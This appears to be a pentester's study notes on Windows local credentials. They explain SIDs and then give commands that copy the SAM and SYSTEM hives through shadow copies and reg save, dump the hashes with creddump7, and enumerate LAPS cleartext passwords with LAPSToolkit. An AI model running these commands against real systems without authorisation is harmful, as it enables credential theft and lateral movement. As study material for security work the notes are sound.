# Local Credentials

* Local administrator account is disabled on desktop edition but enabled on server edition by default
* All local credentials are stored in SAM (Security Account Manager) database with NTLM format
* Windows account has unique SID
  * S-R-I-S
    * S: identify the string as a SID
    * R: revision level (usually 1)
    * I: identifier-authority (often 5)
    * S: subauthority value, will always end with RID (Relative ID)
  * Local administrator has static RID value of 500

## Find SID of local administrator

```bash
PS C:\>$env:computername
DESKTOP-C57VKKJ

PS C:\> [wmi] "Win32_userAccount.Domain='DESKTOP-C57VKKJ',Name='Administrator'"
```

## Where the SAM database locates

```bash
C:\Windows\System32\config\SAM
```

## How to Copy SAM database

### Shadow Copy

<pre class="language-bash"><code class="lang-bash"><strong>C:\>wmic shadowcopy call create Volume='C:\'
</strong><strong>
</strong><strong># Use vssadmin to list shadow
</strong><strong>C:\>vssadmin list shadows
</strong><strong>
</strong><strong># Copy the SAM from created shadow volumn
</strong><strong>C:\>copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\system32\config\sam C:\Users\vuln\Downloads\sam
</strong><strong>
</strong><strong># Windows encryption key is stored in the SYSTEM file
</strong><strong>C:\>copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\system32\config\system C:\Users\vuln\Downloads\system
</strong></code></pre>

### Registry

```bash
C:\> reg save HKLM\sam C:\Users\vuln\Downloads\sam
C:\> reg save HKLM\system C:\Users\vuln\Downloads\system
```

## How to Decrypt SAM

```bash
$ git clone https://github.com/Neohapsis/creddump7
$ cd creddump7
$ python pwdump.py /home/jieliau/system /home/jieliau/sam
```

## LAPS - Local Administrator Password Solution

If there is Group Policy Preference in place to centrally control local administrator password

* LAPS uses _**admpwd.dll**_ to change local administrator password and push the new password to the _**ms-mcs-AdmPwd**_ attribute

### Find the Computer Name and Clear Password

Use _**Get-LAPSComputers**_ method to list all computers that are set up with LAPS and display the hostname, the clear password, etc

```bash
PS C:\Tools> Import-Module .\LAPSToolkit.ps1
PS C:\Tools> Get-LAPSComputers
```

### Find the Groups that can fullly enumerate the LAPS data

```bash
PS C:\Tools> Find-LAPSDelegatedGroups
```

### Enumerate the member of the group

```bash
PS C:\Tools> Get-NetGroupMember -GroupName "LAPS Password Readers"
```
